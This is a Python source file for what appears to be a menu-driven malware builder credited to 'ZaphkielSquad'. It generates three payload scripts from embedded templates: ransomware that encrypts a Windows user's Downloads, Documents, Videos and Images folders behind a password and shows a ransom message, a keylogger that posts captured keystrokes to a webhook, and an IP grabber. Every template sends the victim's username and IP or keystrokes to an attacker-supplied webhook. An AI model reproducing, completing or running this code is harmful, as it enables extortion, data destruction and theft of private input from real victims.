import os
from rgbprint import gradient_print
from datetime import datetime
menu = r"""
                __  ____       __   ______                           __            
               /  |/  / |     / /  / ____/__  ____  ___  _________ _/ /_____  _____
              / /|_/ /| | /| / /  / / __/ _ \/ __ \/ _ \/ ___/ __ `/ __/ __ \/ ___/
             / /  / / | |/ |/ /  / /_/ /  __/ / / /  __/ /  / /_/ / /_/ /_/ / /    
            /_/  /_/  |__/|__/   \____/\___/_/ /_/\___/_/   \__,_/\__/\____/_/     
"""
menu2 = """

[0] Back to main
[1] Ransomware (By ＺaphkielSquad)
[2] KeyLogger (By ＺaphkielSquad)
[3] IP Grabber (By ＺaphkielSquad)
"""

def show_menu():
    gradient_print(menu, menu2, start_color=(0,0,0), end_color=(255,255,255))

def log_with_time(message):
    current_time = datetime.now().strftime("%H:%M:%S")
    print(f"[{current_time}] {message}")


def run():

    File2 = r"""
import os
import getpass
from cryptography.fernet import Fernet, InvalidToken
import requests

rojo = "\033[91m"
url = "https://api.ipify.org"
usuario = getpass.getuser()
ip = requests.get(url).text
webhook = "{{webhook1}}"
data = {
    "content": f"IP: {ip} \n Usuario: {usuario}"
}
requests.post(webhook, json=data)

clave = Fernet.generate_key()
obj = Fernet(clave)

directorios = [
    fr"C:/Users/{usuario}/Downloads",
    fr"C:/Users/{usuario}/Videos",
    fr"C:/Users/{usuario}/Documents",
    fr"C:/Users/{usuario}/Images"
]

for directorio in directorios:
    for archivo in os.listdir(directorio):
        ruta_completa = os.path.join(directorio, archivo)
        if os.path.isfile(ruta_completa):
            try:
                with open(ruta_completa, "rb") as file:
                    contenido = file.read()
                    contenido_encriptado = obj.encrypt(contenido)

                with open(ruta_completa, "wb") as file:
                    file.write(contenido_encriptado)
            except (PermissionError, OSError):
                pass
print(f"{rojo}Tus archivos de tu PC han sido encriptados por el ZSWare.")

contraseña = input(f"{rojo}Escribe la contraseña para recuperar tus archivos: ")

if contraseña == "{{contraseña}}":
    for directorio in directorios:
        for archivo in os.listdir(directorio):
            ruta_completa = os.path.join(directorio, archivo)
            if os.path.isfile(ruta_completa):
                try:
                    with open(ruta_completa, "rb") as file:
                        contenido = file.read()
                        contenido_desencriptado = obj.decrypt(contenido)

                    with open(ruta_completa, "wb") as file:
                        file.write(contenido_desencriptado)
                except (PermissionError, OSError):
                    pass
    print(f"{rojo}Tus archivos han sido desencriptados con éxito")"""
    try:
        gradient_print(f"File Name: ", start_color=(0,0,0), end_color=(255,255,255))
        nombre_archivo = input().strip()
        gradient_print(f"Enter Your Webhook: ", start_color=(0,0,0), end_color=(255,255,255))
        webhook1 = input().strip()
        gradient_print(f"Enter Your New Password: ", start_color=(0,0,0), end_color=(255,255,255))
        contraseña = input().strip()
        code = File2
        code = code.replace("{{webhook1}}", webhook1)
        code = code.replace("{{contraseña}}", contraseña)
        with open(f"{nombre_archivo}.py", "w", encoding="utf-8") as f:
            f.write(code)

        gradient_print(f"[+] Creado {nombre_archivo}.py", start_color=(144,238,144), end_color=(0,100,0))
    except Exception as e:
        gradient_print(f"[-] Error creating the file: {e}", start_color=(255,102,102), end_color=(139,0,0))

def key():
    File1 = r"""
from pynput.keyboard import Key, Listener
import getpass
import requests
import time
import threading

webhook = "{{webhook1}}"
usuario = getpass.getuser()

buffer = []
last_time = time.time()
inactivity_timeout = 10

def presionar_tecla(key):
    global last_time
    last_time = time.time()
    try:
        if isinstance(key, Key):
            if key == Key.space:
                buffer.append(" ")
            elif key == Key.enter:
                buffer.append("\n")
                enviar_datos()
            elif key in {Key.shift, Key.shift_r, Key.shift_l, Key.ctrl_l, Key.ctrl_r, Key.alt_l, Key.alt_r, Key.esc, Key.backspace, Key.caps_lock}:
                return
            else:
                buffer.append(f"[{str(key)}]")
        else:
            buffer.append(str(key).replace("'", ""))
    except:
        pass

def enviar_datos():
    global buffer
    if buffer:
        mensaje = "".join(buffer)
        if mensaje.strip():
            payload = {"content": f"Usuario: {usuario}\nMensaje: {mensaje}"}
            try:
                requests.post(webhook, json=payload)
            except:
                pass
        buffer.clear()

def verificar_inactividad():
    while True:
        time.sleep(inactivity_timeout)
        if time.time() - last_time >= inactivity_timeout and buffer:
            enviar_datos()

threading.Thread(target=verificar_inactividad, daemon=True).start()

def soltar_tecla(key):
    if key == Key.esc:
        return False

with Listener(on_press=presionar_tecla, on_release=soltar_tecla) as listener:
    listener.join()"""
    try:
        gradient_print(f"File Name: ", start_color=(0,0,0), end_color=(255,255,255))
        nombre_archivo = input().strip()
        gradient_print(f"Enter Your Webhook: ", start_color=(0,0,0), end_color=(255,255,255))
        webhook1 = input().strip()
        code = File1
        code = code.replace("{{webhook1}}", webhook1)
        with open(f"{nombre_archivo}.py", "w", encoding="utf-8") as f:
            f.write(code)

        gradient_print(f"[+] Creado {nombre_archivo}.py", start_color=(144,238,144), end_color=(0,100,0))
    except Exception as e:
        gradient_print(f"[-] Error creating the file: {e}", start_color=(255,102,102), end_color=(139,0,0))

def ip():
    File2 = r"""
import getpass
import os
import requests

usuario = getpass.getuser()

url = "https://api.ipify.org"

ip = requests.get(url).text

webhook = "{{webhook2}}"

data = {
    "content": f"usuario: {usuario} \n IP: {ip}"
    }
requests.post(webhook, json=data)"""
    try:
        gradient_print(f"File Name: ", start_color=(0,0,0), end_color=(255,255,255))
        nombre_archivo = input().strip()
        gradient_print(f"Enter Your Webhook: ", start_color=(0,0,0), end_color=(255,255,255))
        webhook2 = input().strip()
        code = File2
        code = code.replace("{{webhook2}}", webhook2)
        with open(f"{nombre_archivo}.py", "w", encoding="utf-8") as f:
            f.write(code)

        gradient_print(f"[+] Creado {nombre_archivo}.py", start_color=(144,238,144), end_color=(0,100,0))
    except Exception as e:
        gradient_print(f"[-] Error creating the file: {e}", start_color=(255,102,102), end_color=(139,0,0))

def main():
    while True:
        os.system('cls' if os.name == 'nt' else 'clear')
        show_menu()
        try:
            gradient_print("┌───( User@IZTool )─/Main ]", start_color=(128, 128, 128), end_color=(255, 255, 255),)
            choice = int(input("└─ $"))
            if choice == 0:
                os.system('python IZ_Tool.py')
                break
            elif choice == 1:
                run()
            elif choice == 2:
                key()
            elif choice == 3:
                ip()
            else:
                log_with_time("\033[31m[!] Invalid choice \033[0m")
        except ValueError:
            log_with_time("\033[31m[!] Please enter a valid number\033[0m")
        input("\nPress Enter to return to the main menu...\033[0m")

if __name__ == "__main__":
    main()
